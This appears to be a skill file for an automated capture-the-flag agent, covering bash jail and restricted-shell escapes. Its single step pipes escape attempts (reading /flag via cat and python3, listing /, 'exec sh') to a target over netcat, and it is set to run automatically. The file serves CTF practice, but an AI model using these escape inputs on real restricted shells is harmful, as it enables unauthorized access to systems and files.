---
id: gap-misc-bash-jail
name: Bash jail escape
description: Test restricted-shell and bash jail escapes with builtins and file descriptors.
category: misc
triggers: [bash jail, restricted shell, rbash, shell escape]
tools: [bash, python3]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [misc-category-overview, challenge-dog-8b2afb]
references: [skill:misc-category-overview, skill:challenge-dog-8b2afb]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Bash jail

Target should be `host:port` for the restricted shell.

## Steps

### 1. Test shell escapes

```bash
TARGET="{target}"
TARGET="${TARGET#http://}"; TARGET="${TARGET#https://}"
for p in 'cat /flag' 'ls -la /' 'echo $SHELL' 'python3 -c "print(open(\"/flag\").read())"' 'exec sh'; do
  echo "== $p"
  printf '%s\n' "$p" | timeout 8 nc "${TARGET%%:*}" "${TARGET##*:}" 2>/dev/null | head -20
done
```

## Expected

A shell escape or direct file read of the flag.
